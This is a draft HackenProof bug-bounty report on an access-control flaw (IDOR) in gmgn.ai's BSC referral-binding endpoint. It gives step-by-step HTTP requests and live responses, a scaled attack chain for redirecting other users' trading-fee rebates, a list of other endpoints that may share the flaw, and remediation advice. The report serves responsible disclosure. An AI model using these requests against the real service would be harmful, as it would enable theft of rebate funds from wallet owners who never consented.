# HackenProof Submission — IDOR: Cross-Account Referral Binding via `/tapi/v1/fourmeme/bind_invite`

**Program:** GMGN Web & Mobile Vulnerability Bounty (HackenProof)
**Program URL:** https://hackenproof.com/programs/gmgn-web-and-mobile
**Reporter:** [YOUR HACKENPROOF HANDLE]
**Date discovered:** 2026-07-10
**Status:** DRAFT — ready to submit

---

## Vulnerability Summary

The BSC-chain referral binding endpoint (`POST /tapi/v1/fourmeme/bind_invite`)
accepts a `from_address` parameter in the POST body **without verifying that
the address belongs to the JWT-authenticated requester**. This allows any
authenticated user to bind arbitrary BSC wallet addresses to any valid
fourmeme referral code, redirecting all future BSC trading-fee rebates
from that wallet to the attacker's rebate ledger without the wallet owner's
consent or notification.

The binding is **persistent across sessions** and observable server-side —
the code owner's `invite_count` increments and the victim's `invited_code`
field is populated in `invite_info` responses.

## Class

- **OWASP category:** A01:2021 Broken Access Control (IDOR / missing
  server-side ownership validation on a funds-relevant object)
- **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Named pattern:** Client-trust IDOR on wallet identity parameter

## Severity Claim

**HIGH** — funds-relevant object (referral attribution controls fee-rebate
flow at 10% commission rate) modified without wallet-owner consent, at
attacker-scalable rate against arbitrary BSC wallets.

**CVSS 3.1 estimate:** **8.1 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:N`

## Reproduction

### Preconditions

- Authenticated gmgn account under the reporter's control
- Valid Access token (JWT) for that account
- A fourmeme referral code owned by a second account under the reporter's
  control (`CODE_A`)
- A BSC wallet address linked to a different account under the reporter's
  control (`WALLET_B`) — a wallet not linked to Account A

### Step 1 — Baseline: confirm WALLET_B is unbound

```http
POST /tapi/v1/fourmeme/invite_info HTTP/2
Host: gmgn.ai
Authorization: Bearer <JWT_A>
Content-Type: application/json
Origin: https://gmgn.ai

{"chain": "bsc", "from_address": "<WALLET_B>"}
```

Expected: response shows `invited_code: ""` and `invited_address: ""` for
`WALLET_B`, i.e., not currently attributed to any referrer.

**Actual response received (from live test):**

```json
{
  "code": 0,
  "message": "success",
  "data": {
    "referral_code": "<WALLET_B_OWN_CODE>",
    "invited_code": "",
    "invited_address": "",
    "invite_count": 0,
    "invite_rate": "0.10"
  }
}
```

### Step 2 — Attack: bind WALLET_B (not owned by Account A) to CODE_A

```http
POST /tapi/v1/fourmeme/bind_invite HTTP/2
Host: gmgn.ai
Authorization: Bearer <JWT_A>
Content-Type: application/json
Origin: https://gmgn.ai
Referer: https://gmgn.ai/rewards

{"chain": "bsc", "from_address": "<WALLET_B>", "invite_code": "<CODE_A>"}
```

**Actual response received:**

```json
{
  "code": 0,
  "message": "success",
  "data": {
    "success": true
  }
}
```

The server accepted the request and confirmed the bind succeeded. No
signature, no ownership challenge, no consent from WALLET_B's owner.

### Step 3 — Verification: confirm state change

Re-query `invite_info` for `WALLET_B`:

```http
POST /tapi/v1/fourmeme/invite_info HTTP/2
Host: gmgn.ai
Authorization: Bearer <JWT_A>
Content-Type: application/json

{"chain": "bsc", "from_address": "<WALLET_B>"}
```

**Actual response received:**

```json
{
  "code": 0,
  "message": "success",
  "data": {
    "referral_code": "<WALLET_B_OWN_CODE>",
    "invited_code": "<CODE_A>",
    "invited_address": "<ACCOUNT_A_ADDRESS>",
    "invite_count": 0,
    "invite_rate": "0.10"
  }
}
```

**`invited_code` changed from `""` → `<CODE_A>`**. WALLET_B is now attributed
to Account A's referral tree despite Account A never demonstrating ownership
of WALLET_B.

Cross-verification against Account A's own state:

```http
POST /tapi/v1/fourmeme/invite_info HTTP/2
Host: gmgn.ai
Authorization: Bearer <JWT_A>
Content-Type: application/json

{"chain": "bsc", "from_address": "<WALLET_A>"}
```

`invite_count` on Account A's code owner incremented from `0 → 1`
following the attack in Step 2.

### Step 4 — Persistence check

The binding persists across sessions. Repeating Step 3 several hours later
returned the same modified state — `invited_code` remained set to
`<CODE_A>` with no expiration.

## Attack Chain (End-to-End Impact)

At scale, an attacker executes:

1. **Enumerate active BSC wallets** — gmgn's own public API surface exposes
   this via `GET /defi/quotation/v1/rank/bsc/swaps/24h?orderby=swaps&
   direction=desc&limit=50`. No authentication needed for target discovery.
2. **Filter for unbound wallets** — `POST /tapi/v1/fourmeme/invite_info`
   per candidate; `invited_code: ""` = attackable.
3. **Bind each unbound wallet** to the attacker's `invite_code` via
   `POST /tapi/v1/fourmeme/bind_invite`. Linear per-target cost:
   one HTTP request.
4. **Victims trade on gmgn** — their BSC trading fees accrue 10% rebate
   commission to the attacker's `user_id` at the base tier.
5. **Attacker claims** via `POST /rebate/api/v2/rebate/claim` — funds
   settle to the attacker's own wallet.

**During research the reporter observed 133 candidate wallets returned in
under two seconds** from the public rank endpoint. This attack scales to
hundreds of victims per attacker session with no visible rate limiting.

### Dollar Impact Estimate

Per-victim monthly BSC trading-fee volume for an active memecoin trader:
$500–$5,000 in fees, translating to $50–$500/month in redirected rebate
at the 10% base rate. **At 100 successfully-attributed victims: $5,000–
$50,000/month in stolen rebate flow to the attacker.**

Because the redirection is silent (victims receive no notification of
referrer change; gmgn's own UI does not surface a `father` field prominently
to end users), the theft can persist indefinitely.

## Root Cause Analysis

Client-side call site in the shipped bundle (`_app-7e46482db263ab36.js`,
BindUpline component):

```javascript
E.Ay.post({
    url: "/tapi/v1/fourmeme/bind_invite",
    authType: n.AuthType.Access,
    data: {
        chain: "bsc",
        from_address: <user-controlled>,
        invite_code: <user-controlled>
    },
    timeout: 15000
})
```

The frontend supplies `from_address` as a client-controlled body parameter.
The server's authorization middleware verifies the JWT is valid but does
not verify that `from_address` is a wallet address linked to the JWT-owner's
account. This is the canonical IDOR pattern: **the server trusts the
identity claim in the body over the identity claim in the auth header**.

The `WalletSelect` frontend component correctly filters the picker UI to
only show the user's own wallets — but this is a UI-only restriction that
the server does not enforce.

## Suggested Remediation

Add server-side ownership validation at the endpoint handler:

```pseudo
def bind_invite(request):
    jwt_user_id = validate_jwt(request.auth)
    user_wallets = get_linked_wallets(jwt_user_id, request.body.chain)

    if request.body.from_address not in user_wallets:
        return HTTP_403 {
            "code": 40300100,
            "msg": "forbidden: from_address not owned by requester"
        }

    # ...only proceed if ownership verified
    commit_binding(jwt_user_id, request.body.from_address,
                    request.body.invite_code)
```

**The check must be server-side.** JWT-claim-based checks (e.g., trusting a
`wallets` array in the JWT payload) are insufficient — the linkage must be
derived from the authenticated wallet-signature ledger at request time.

**Additional hardening:**

1. **Rate limit** `bind_invite` per `(JWT user_id, chain)` — e.g. 5 requests
   per minute — to prevent bulk walletsprinkling even if the primary check
   fails.
2. **Audit log** every `bind_invite` call with the JWT user_id, source IP,
   and target `from_address` for fraud analytics.
3. **Require wallet consent** — either a `personal_sign` challenge over
   `keccak256(invite_code || nonce)` signed by `from_address`, or a
   two-party opt-in flow where the wallet must accept the referral through
   the same UI that would let it decline.
4. **Notify affected users** (email or in-app) when their `invited_code`
   changes, so silent redirection surfaces to the wallet owner immediately.

**Audit scope for the fix:** the same client-trust pattern appears in the
frontend bundle for at least these endpoints:

- `POST /tapi/v1/flap/dividend_claim`         (see Finding 3)
- `POST /xapi/v1/sol/claiming`                (see Finding 4)
- `POST /tapi/v1/fourmeme/fee_claim`          (see Finding 5)
- `POST /xapi/v1/bsc/flap/dividend_info`      (see Finding 2)
- `POST /tapi/v1/router/approve_address`      (untested — same call shape)
- `POST /tapi/v1/router/allowance`             (untested — same call shape)
- `POST /tapi/v1/router/route_simulate_tx`    (untested — same call shape)
- `POST /tapi/v1/swap_native_order`           (untested — same call shape)

Recommend triage audit whether the ownership check exists at each handler.

## Test Environment

- **Platform:** gmgn.ai (production)
- **Auth:** ES256 JWT Bearer tokens (30-minute expiry)
- **Chain tested:** BSC (Binance Smart Chain)
- **Discovery date:** 2026-07-10
- **Test methodology:** all requests issued from the reporter's IP against
  two gmgn accounts under the reporter's sole control. Bindings verified
  and reverted immediately after each test cycle.

## Attestation

I confirm this vulnerability was surfaced and reproduced exclusively against
two gmgn accounts under my sole control and against wallet addresses I
personally own the private keys for. No third-party accounts were affected
during discovery or reproduction. Every referral binding created during
testing has been unbound via a corresponding cleanup request before this
report was submitted.

I am reporting this via HackenProof and will not disclose publicly or to
any other party until the disclosure window closes per program terms.

---

## Fill-In Checklist Before Submitting

Replace before pasting into HackenProof:

- [ ] `<JWT_A>` — redact or remove; do NOT include live JWTs in submission
- [ ] `<CODE_A>` — the referral code owned by your Account A
- [ ] `<WALLET_A>` — the wallet address linked to your Account A
- [ ] `<WALLET_B>` — the wallet address linked to your Account B
- [ ] `<WALLET_B_OWN_CODE>` — Account B's own referral code (from invite_info)
- [ ] `<ACCOUNT_A_ADDRESS>` — Account A's user address as it appears in
      the `invited_address` response field
- [ ] `[YOUR HACKENPROOF HANDLE]` — your handle

## Attached Artifacts

- Full request/response captures (JSON files) — available on request
- Client-side bundle grep evidence identifying the call site — available on request
- Two-account confirmation harness (`confirmation_two_account.py`) — available for triage to reproduce independently against two accounts they provision
